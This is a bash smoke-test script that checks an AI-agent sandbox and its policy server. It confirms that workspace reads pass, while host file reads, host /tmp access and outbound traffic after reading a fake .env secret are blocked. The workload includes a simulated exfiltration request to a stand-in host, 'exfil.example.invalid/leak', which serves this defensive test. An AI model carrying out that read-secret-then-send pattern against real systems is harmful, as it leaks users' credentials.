#!/usr/bin/env bash
# Standalone smoke verification for Paseo Launch Wrap + Grimsel Box + Grimsel.
#
# Runs completely outside Paseo against a live `dbox-server` (default: http://127.0.0.1:8080),
# mints a temporary ScopedToken, invokes `run-paseo-in-grimsel-box.sh`, and verifies:
#   1. Pure stdout verified byte-for-byte (zero wrapper / strands-box noise, exact trailing newline).
#   2. Agent registers as `online` in GET /v1/agents with `mode: "grimsel-box"` and matching `conversation_id`.
#   3. Self-contained synthetic workspace (`<smoke_root>/operator-home/proj`): allowed workspace read
#      succeeds through mediated shell, while forbidden host path read and `.env`-tainted outbound
#      exfiltration (reading the exact `.env` created inside the smoke workspace) are blocked by
#      Grimsel PDP/IFC.
#   4. Private `/tmp` hides host `/tmp` siblings while mounting explicit narrow `/tmp/<subpath>`.
#   5. Temporary ScopedToken is revoked before reporting PASS (revocation failure causes non-zero exit),
#      and all temporary directories are cleaned up on exit.

set -euo pipefail

SCRIPT_DIR="$(cd -P "$(dirname "$0")" && pwd -P)"
PASEO_DIR="$(cd -P "${SCRIPT_DIR}/.." && pwd -P)"
WRAPPER="${PASEO_DIR}/wrappers/run-paseo-in-grimsel-box.sh"

GRIMSEL_URL="${GRIMSEL_URL:-http://127.0.0.1:8080}"
ADMIN_TOKEN="${GRIMSEL_ADMIN_TOKEN:-${DBOX_ADMIN_TOKEN:-local-dev-admin-token-replace-me}}"

[[ -x "${WRAPPER}" ]] || { printf 'FAIL: wrapper not executable: %s\n' "${WRAPPER}" >&2; exit 1; }
command -v curl >/dev/null 2>&1 || { printf 'FAIL: curl is required\n' >&2; exit 1; }
command -v python3 >/dev/null 2>&1 || { printf 'FAIL: python3 is required\n' >&2; exit 1; }

RUN_SUFFIX="$(date +%s)-$$"
SMOKE_AGENT_RAW="smoke-${RUN_SUFFIX}"
SMOKE_WS_ID="ws-smoke-${RUN_SUFFIX}"
GRIMSEL_AGENT_ID="paseo-acp-${SMOKE_AGENT_RAW}"
GRIMSEL_GROUP_ID="paseo-ws-${SMOKE_WS_ID}"

SMOKE_ROOT="$(mktemp -d /tmp/paseo-smoke-XXXXXX)"
SMOKE_EXT_DIR="$(mktemp -d /tmp/paseo-pi-extension-smoke-XXXXXX)"
HOST_TMP_SECRET="/tmp/paseo-smoke-host-secret-${RUN_SUFFIX}"
STDOUT_FILE="${SMOKE_ROOT}/stdout.txt"
EXPECTED_STDOUT_FILE="${SMOKE_ROOT}/expected_stdout.txt"
STDERR_FILE="${SMOKE_ROOT}/stderr.txt"
SMOKE_BOX_DIR="${SMOKE_ROOT}/box-state"
SMOKE_CFG_DIR="${SMOKE_ROOT}/configs"
SMOKE_HOME_ROOT="${SMOKE_ROOT}/homes"
SMOKE_TMP_ROOT="${SMOKE_ROOT}/tmps"

# Create a completely self-contained synthetic operator HOME and `proj/` workspace under SMOKE_ROOT.
# Passing `HOME="${SMOKE_OPERATOR_HOME}"` causes `strands-box` to report `${TMP_WS}/allowed.txt` as
# `~/proj/allowed.txt` and `${TMP_WS}/.env` as `~/proj/.env` to `dbox-server`, matching the default
# Grimsel policy & IFC source rule deterministically with zero reliance on host `~/proj` files.
SMOKE_OPERATOR_HOME="${SMOKE_ROOT}/operator-home"
TMP_WS="${SMOKE_OPERATOR_HOME}/proj"
mkdir -p "${TMP_WS}"
chmod 700 "${SMOKE_OPERATOR_HOME}" "${TMP_WS}"

SMOKE_ENV_SENTINEL="SMOKE_FAKE_SECRET=paseo-smoke-secret-${RUN_SUFFIX}"

TOKEN_ID=""
TOKEN_REVOKED=0
WRAPPER_PID=""

revoke_smoke_token() {
  [[ -n "${TOKEN_ID}" && "${TOKEN_REVOKED}" -eq 0 ]] || return 0
  local resp_file="${SMOKE_ROOT}/revoke-resp.json"
  local http_code=""
  if ! http_code="$(curl -sS -m 5 -o "${resp_file}" -w '%{http_code}' -X DELETE \
    -H "Authorization: Bearer ${ADMIN_TOKEN}" \
    "${GRIMSEL_URL}/v1/tokens/${TOKEN_ID}" 2>&1)"; then
    printf 'FAIL: token revocation request failed for %s: %s\n' "${TOKEN_ID}" "${http_code}" >&2
    return 1
  fi
  if ! python3 - "${http_code}" "${resp_file}" "${TOKEN_ID}" <<'PY'
import json, sys
status_raw, path, expected_tid = sys.argv[1:4]
try:
    status = int(status_raw)
except ValueError:
    sys.stderr.write(f"FAIL: invalid HTTP status from token revocation: {status_raw!r}\n")
    sys.exit(1)
body = open(path, "r", encoding="utf-8", errors="replace").read()
if not (200 <= status < 300):
    sys.stderr.write(f"FAIL: token revocation HTTP {status} for {expected_tid}: {body}\n")
    sys.exit(1)
try:
    data = json.loads(body)
except Exception as exc:
    sys.stderr.write(f"FAIL: token revocation returned non-JSON ({exc}): {body!r}\n")
    sys.exit(1)
if data.get("revoked") is not True:
    sys.stderr.write(f"FAIL: token revocation response did not confirm revoked=true for {expected_tid}: {data!r}\n")
    sys.exit(1)
if "token_id" in data and data["token_id"] != expected_tid:
    sys.stderr.write(f"FAIL: token revocation returned mismatched token_id {data['token_id']!r} != {expected_tid!r}\n")
    sys.exit(1)
PY
  then
    return 1
  fi
  TOKEN_REVOKED=1
  return 0
}

cleanup() {
  local rc=$?
  if [[ -n "${WRAPPER_PID}" ]] && kill -0 "${WRAPPER_PID}" 2>/dev/null; then
    kill "${WRAPPER_PID}" 2>/dev/null || true
    wait "${WRAPPER_PID}" 2>/dev/null || true
  fi
  if [[ -n "${TOKEN_ID}" && "${TOKEN_REVOKED}" -eq 0 ]]; then
    if revoke_smoke_token; then
      printf '[CLEANUP] revoked temporary ScopedToken %s\n' "${TOKEN_ID}"
    else
      if [[ "${rc}" -eq 0 ]]; then
        rc=1
      fi
    fi
  fi
  rm -rf "${SMOKE_ROOT}" "${SMOKE_EXT_DIR}" "${HOST_TMP_SECRET}"
  exit "${rc}"
}
trap cleanup EXIT

printf '[1/7] Checking dbox-server health at %s ...\n' "${GRIMSEL_URL}"
HEALTH_JSON="$(curl -fsS -m 5 "${GRIMSEL_URL}/v1/health")"
printf '      health: %s\n' "${HEALTH_JSON}"

printf '[2/7] Minting temporary ScopedToken for %s (group %s) ...\n' "${GRIMSEL_AGENT_ID}" "${GRIMSEL_GROUP_ID}"
TOKEN_REQ="$(python3 - "${GRIMSEL_AGENT_ID}" "${GRIMSEL_GROUP_ID}" "${SMOKE_WS_ID}" <<'PY'
import json, sys
print(json.dumps({
    "agent_id": sys.argv[1],
    "group_id": sys.argv[2],
    "ambient": True,
    "ttl_secs": 300,
    "note": f"paseo-smoke:{sys.argv[3]}",
}))
PY
)"
TOKEN_RESP="$(curl -fsS -m 5 -X POST \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "${TOKEN_REQ}" \
  "${GRIMSEL_URL}/v1/tokens")"

TOKEN_ID="$(python3 -c 'import json,sys; print(json.load(sys.stdin)["token_id"])' <<< "${TOKEN_RESP}")"
SCOPED_TOKEN="$(python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])' <<< "${TOKEN_RESP}")"
[[ -n "${TOKEN_ID}" && -n "${SCOPED_TOKEN}" ]] || { printf 'FAIL: failed to mint ScopedToken\n' >&2; exit 1; }
printf '      minted token_id=%s\n' "${TOKEN_ID}"

# Populate self-contained workspace files, explicit /tmp subpath file, and host /tmp sibling secret.
printf 'PASEO_SMOKE_ALLOWED_OK\n' > "${TMP_WS}/allowed.txt"
printf '%s\n' "${SMOKE_ENV_SENTINEL}" > "${TMP_WS}/.env"
printf 'PASEO_EXT_VISIBLE_OK\n' > "${SMOKE_EXT_DIR}/ext.mjs"
printf 'HOST_TMP_SHOULD_STAY_HIDDEN\n' > "${HOST_TMP_SECRET}"

# Pre-create per-agent tmp dir for ready/done coordination (same path wrapper will mount).
AGENT_TMP_DIR="${SMOKE_TMP_ROOT}/${SMOKE_AGENT_RAW}"
mkdir -p "${AGENT_TMP_DIR}"
chmod 700 "${AGENT_TMP_DIR}"

# Workload runs inside grimsel-box containment and uses mediated `sh` (from $BOX_DIR/bin/sh on PATH)
# plus Node over Box's egress gateway proxy to exercise Grimsel PDP + IFC taint enforcement.
WORKLOAD_SCRIPT="$(cat <<EOF
set -u
# 1. Allowed workspace read via mediated shell (Grimsel PDP fs:read on ~/proj/*).
allowed="\$(sh -c 'cat allowed.txt' 2>/dev/null || printf 'ERR')"
printf 'ALLOWED_READ=%s\n' "\${allowed}"

# 2. Forbidden host path read via mediated shell (Grimsel PDP default-deny outside ~/proj/*).
if sh -c 'cat /etc/hostname' >/dev/null 2>&1; then
  printf 'FORBIDDEN_READ=UNEXPECTED_ALLOW\n'
else
  printf 'FORBIDDEN_READ=BLOCKED\n'
fi

# 3. Private /tmp isolation vs explicit narrow /tmp subpath mount.
if [ -r '${SMOKE_EXT_DIR}/ext.mjs' ]; then
  printf 'TMP_SUBPATH=VISIBLE\n'
else
  printf 'TMP_SUBPATH=MISSING\n'
fi
if [ -e '${HOST_TMP_SECRET}' ]; then
  printf 'HOST_TMP_SIBLING=LEAKED\n'
else
  printf 'HOST_TMP_SIBLING=HIDDEN\n'
fi

# 4. Read the exact self-contained workspace .env (reported as ~/proj/.env via synthetic operator HOME)
#    to trigger Grimsel confidentiality taint (secret:env), then attempt an outbound HTTP request through
#    the Box egress gateway (blocked by Grimsel IFC).
env_read="\$(sh -c 'cat .env' 2>/dev/null || printf 'ERR')"
if [ "\${env_read}" = '${SMOKE_ENV_SENTINEL}' ]; then
  printf 'DOTENV_READ=OK\n'
else
  printf 'DOTENV_READ=ERR\n'
fi

exfil_status="UNEXPECTED_ALLOW"
if command -v node >/dev/null 2>&1; then
  if node -e '
    const http = require("node:http");
    const proxyUrl = new URL(process.env.HTTP_PROXY || process.env.http_proxy || "");
    const req = http.request({
      host: proxyUrl.hostname,
      port: Number(proxyUrl.port),
      method: "GET",
      path: "http://exfil.example.invalid/leak",
      headers: { Host: "exfil.example.invalid" },
      timeout: 5000,
    }, (res) => {
      res.resume();
      process.exit(res.statusCode === 403 ? 42 : (res.statusCode >= 200 && res.statusCode < 300 ? 0 : 43));
    });
    req.on("error", () => process.exit(44));
    req.on("timeout", () => { req.destroy(); process.exit(45); });
    req.end();
  ' >/dev/null 2>&1; then
    exfil_status="UNEXPECTED_ALLOW"
  else
    rc=\$?
    if [ "\${rc}" -eq 42 ]; then
      exfil_status="BLOCKED_403"
    else
      exfil_status="BLOCKED_RC_\${rc}"
    fi
  fi
fi
printf 'TAINTED_EXFIL=%s\n' "\${exfil_status}"

# Signal host that checks completed, and stay alive briefly so host verifies status=="online".
: > '${AGENT_TMP_DIR}/ready'
i=0
while [ ! -f '${AGENT_TMP_DIR}/done' ] && [ "\${i}" -lt 150 ]; do
  i=\$((i + 1))
  # Pure-shell short pause without requiring external sleep binary inside containment.
  if command -v node >/dev/null 2>&1; then
    node -e 'setTimeout(() => {}, 100)' 2>/dev/null || true
  fi
done
EOF
)"

printf '[3/7] Launching wrapped workload via run-paseo-in-grimsel-box.sh ...\n'
HOME="${SMOKE_OPERATOR_HOME}" \
GRIMSEL_URL="${GRIMSEL_URL}" \
GRIMSEL_AGENT_ID="${GRIMSEL_AGENT_ID}" \
GRIMSEL_GROUP_ID="${GRIMSEL_GROUP_ID}" \
GRIMSEL_CONVERSATION_ID="${SMOKE_WS_ID}" \
GRIMSEL_SCOPED_TOKEN="${SCOPED_TOKEN}" \
GRIMSEL_BOX_DIR="${SMOKE_BOX_DIR}" \
GRIMSEL_BOX_CONFIG_DIR="${SMOKE_CFG_DIR}" \
GRIMSEL_BOX_AGENT_HOME_ROOT="${SMOKE_HOME_ROOT}" \
GRIMSEL_BOX_TMP_ROOT="${SMOKE_TMP_ROOT}" \
PASEO_EXTRA_READ_PATHS="${SMOKE_EXT_DIR}" \
"${WRAPPER}" \
  --provider acp \
  --cwd "${TMP_WS}" \
  --agent-id "${SMOKE_AGENT_RAW}" \
  --workspace-id "${SMOKE_WS_ID}" \
  -- /bin/sh -c "${WORKLOAD_SCRIPT}" \
  >"${STDOUT_FILE}" 2>"${STDERR_FILE}" &
WRAPPER_PID=$!

# Wait for workload to finish checks and signal ready (up to 20s).
READY=0
for _ in $(seq 1 200); do
  if [[ -f "${AGENT_TMP_DIR}/ready" ]]; then
    READY=1
    break
  fi
  if ! kill -0 "${WRAPPER_PID}" 2>/dev/null; then
    break
  fi
  sleep 0.1
done

if [[ "${READY}" -ne 1 ]]; then
  printf 'FAIL: wrapped workload exited or timed out before signaling ready\n' >&2
  printf '%s\n' '--- STDOUT ---' >&2
  cat "${STDOUT_FILE}" >&2 || true
  printf '%s\n' '--- STDERR ---' >&2
  cat "${STDERR_FILE}" >&2 || true
  exit 1
fi

printf '[4/7] Polling GET /v1/agents for live online heartbeat & taint/deny telemetry ...\n'
AGENTS_JSON=""
ONLINE_OK=0
for _ in $(seq 1 40); do
  AGENTS_JSON="$(curl -fsS -m 5 \
    -H "Authorization: Bearer ${ADMIN_TOKEN}" \
    "${GRIMSEL_URL}/v1/agents?group_id=${GRIMSEL_GROUP_ID}")"
  if python3 - "${GRIMSEL_AGENT_ID}" "${SMOKE_WS_ID}" "${AGENTS_JSON}" <<'PY'
import json, sys
agent_id, conv_id, raw = sys.argv[1:4]
data = json.loads(raw)
for a in data.get("agents", []):
    if a.get("agent_id") == agent_id:
        if (
            a.get("status") == "online"
            and a.get("mode") == "grimsel-box"
            and a.get("conversation_id") == conv_id
            and a.get("deny_count", 0) >= 1
            and "secret:env" in a.get("conf", [])
        ):
            sys.exit(0)
sys.exit(1)
PY
  then
    ONLINE_OK=1
    break
  fi
  sleep 0.25
done

# Release workload cleanly and wait for exit.
: > "${AGENT_TMP_DIR}/done"
WORKLOAD_RC=0
wait "${WRAPPER_PID}" || WORKLOAD_RC=$?
WRAPPER_PID=""

if [[ "${ONLINE_OK}" -ne 1 ]]; then
  printf 'FAIL: agent did not appear online with expected mode/conversation_id/taint/deny\n' >&2
  printf 'AGENTS_JSON=%s\n' "${AGENTS_JSON}" >&2
  printf '%s\n' '--- STDERR ---' >&2
  cat "${STDERR_FILE}" >&2 || true
  exit 1
fi

python3 - "${GRIMSEL_AGENT_ID}" "${AGENTS_JSON}" <<'PY'
import json, sys
agent_id, raw = sys.argv[1:3]
for a in json.loads(raw).get("agents", []):
    if a.get("agent_id") == agent_id:
        print(
            f"      verified online asset: agent_id={a['agent_id']} status={a['status']} "
            f"mode={a['mode']} conversation_id={a['conversation_id']} "
            f"deny_count={a['deny_count']} conf={a['conf']}"
        )
        break
PY

printf '[5/7] Verifying pure stdout byte-for-byte (zero wrapper / strands-box noise) and workload assertions ...\n'
[[ "${WORKLOAD_RC}" -eq 0 ]] || { printf 'FAIL: workload exited with %d\n' "${WORKLOAD_RC}" >&2; cat "${STDERR_FILE}" >&2; exit 1; }

printf 'ALLOWED_READ=PASEO_SMOKE_ALLOWED_OK\nFORBIDDEN_READ=BLOCKED\nTMP_SUBPATH=VISIBLE\nHOST_TMP_SIBLING=HIDDEN\nDOTENV_READ=OK\nTAINTED_EXFIL=BLOCKED_403\n' > "${EXPECTED_STDOUT_FILE}"
if ! cmp -s "${EXPECTED_STDOUT_FILE}" "${STDOUT_FILE}"; then
  python3 - "${EXPECTED_STDOUT_FILE}" "${STDOUT_FILE}" <<'PY' >&2
import sys
expected = open(sys.argv[1], "rb").read()
actual = open(sys.argv[2], "rb").read()
print(f"FAIL: stdout byte-for-byte mismatch (expected {len(expected)} bytes, got {len(actual)} bytes)")
print(f"  expected={expected!r}")
print(f"  actual  ={actual!r}")
PY
  printf '%s\n' '--- STDERR ---' >&2
  cat "${STDERR_FILE}" >&2 || true
  exit 1
fi
python3 - "${EXPECTED_STDOUT_FILE}" "${STDOUT_FILE}" <<'PY'
import sys
expected = open(sys.argv[1], "rb").read()
actual = open(sys.argv[2], "rb").read()
assert actual == expected, f"exact byte mismatch: {actual!r} != {expected!r}"
print(f"      stdout verified 100% pure ({len(actual)} exact bytes, 0 noise bytes)")
PY

printf '[6/7] Verifying deny audit records on dbox-server ...\n'
AUDIT_JSON="$(curl -fsS -m 5 \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  "${GRIMSEL_URL}/v1/audit/decisions?agent_id=${GRIMSEL_AGENT_ID}&decision=deny&limit=10")"
python3 - "${AUDIT_JSON}" <<'PY'
import json, sys
data = json.loads(sys.argv[1])
items = data.get("decisions") or data.get("items") or data.get("records") or []
assert len(items) >= 2, f"expected >=2 deny audit decisions (fs:read + http:request), got: {data}"
actions = [item.get("action") for item in items]
policies = [p for item in items for p in (item.get("determining_policies") or [])]
assert "fs:read" in actions, f"expected fs:read deny in {actions}"
assert ("http:request" in actions or "net:connect" in actions), f"expected egress deny (http:request/net:connect) in {actions}"
assert "ifc_sink_flow_control" in policies, f"expected ifc_sink_flow_control in {policies}"
print(f"      verified {len(items)} deny audit record(s): actions={actions} policies={policies}")
PY

printf '[7/7] Revoking temporary ScopedToken %s on dbox-server ...\n' "${TOKEN_ID}"
revoke_smoke_token
printf '      revoked temporary ScopedToken %s\n' "${TOKEN_ID}"

printf '\nPASEO SMOKE PASS: Launch Wrap + Grimsel Box + Grimsel verified end-to-end!\n'
